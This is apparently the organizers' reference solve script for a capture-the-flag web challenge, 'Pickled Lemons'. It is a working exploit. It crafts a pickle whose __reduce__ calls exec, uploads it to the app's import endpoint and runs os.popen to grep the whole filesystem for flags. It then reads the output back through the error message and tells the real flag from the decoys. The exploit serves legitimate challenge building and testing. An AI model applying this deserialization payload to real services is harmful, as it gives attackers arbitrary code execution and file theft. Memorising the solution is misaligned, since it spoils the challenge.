#!/usr/bin/env python3
"""
Reference solve for Pickled Lemons.

Crafts a pickle whose __reduce__ targets builtins.exec (allowed by
card_codec.RestrictedLoader's allowlist) to run arbitrary code during
RestrictedLoader(...).load(). The import route catches the resulting
exception and renders str(e) on the page -- so whatever text the exec'd
code raises as an Exception message comes back in the response.

As of the container's current layout, the real flag is NOT at a fixed,
guessable path like /flag.txt -- it's written to a deliberately
non-obvious, nested location by entrypoint.sh at container start (see
that file). So instead of just `cat`-ing a known path, this payload
actually SEARCHES the filesystem for anything flag-shaped
(`grep -r "L3m0n{" /`), the same way a player would have to once
they've landed the exec(). That search also turns up the two decoy
flags planted at the obvious spots (/app/flag.txt, /tmp/flag.txt) --
this script tells them apart from the real one the same way a human
would: the decoys are made of one repeated character, the real flag
isn't.

(The app's own source never spells out that it uses the stdlib pickle
module -- card_codec.py resolves its backend dynamically by a
split-apart module name specifically so a plain grep for "pickle"
across the shipped source doesn't hand this away. This solve script,
which is organizer-only tooling never shown to players, just uses
`pickle` directly since there's no reason to obfuscate our own code.)

Usage: python3 solve.py http://localhost:5004
"""
import base64
import pickle
import re
import sys

import requests

SEARCH_CODE = (
    "import os\n"
    "out = os.popen('grep -rH --exclude-dir=proc --exclude-dir=sys "
    "\"L3m0n{\" / 2>/dev/null').read()\n"
    "raise Exception(out)\n"
)


class Exploit:
    def __reduce__(self):
        return (exec, (SEARCH_CODE,))


def is_decoy(hexpart: str) -> bool:
    return len(set(hexpart)) == 1


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5004"

    payload = base64.b64encode(pickle.dumps(Exploit()))

    s = requests.Session()
    resp = s.post(
        f"{base}/import",
        files={"card": ("evil.lemoncard", payload, "application/octet-stream")},
        timeout=10,
    )
    resp.raise_for_status()

    text = resp.text
    marker = "Import failed: "
    idx = text.find(marker)
    if idx == -1:
        print("[-] Did not find an import-failed error message. Full response:")
        print(text)
        sys.exit(1)

    start = idx + len(marker)
    end = text.find("</p>", start)
    search_output = text[start:end].strip()

    print("[+] Filesystem search results (paths : flag-shaped strings found):")
    print(search_output)

    matches = re.findall(r"(\S+):.*?(L3m0n\{([0-9a-fA-F]{32})\})", search_output)
    if not matches:
        print("[-] No flag-shaped strings found in the search output.")
        sys.exit(1)

    real = [(path, flag) for path, flag, hexpart in matches if not is_decoy(hexpart)]
    decoys = [(path, flag) for path, flag, hexpart in matches if is_decoy(hexpart)]

    print(f"\n[+] Found {len(decoys)} decoy(s): {[p for p, _ in decoys]}")
    if not real:
        print("[-] Every match found looks like a decoy (repeated-character body).")
        sys.exit(1)

    path, flag = real[0]
    print(f"[+] Real flag found at {path}")
    print(f"[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
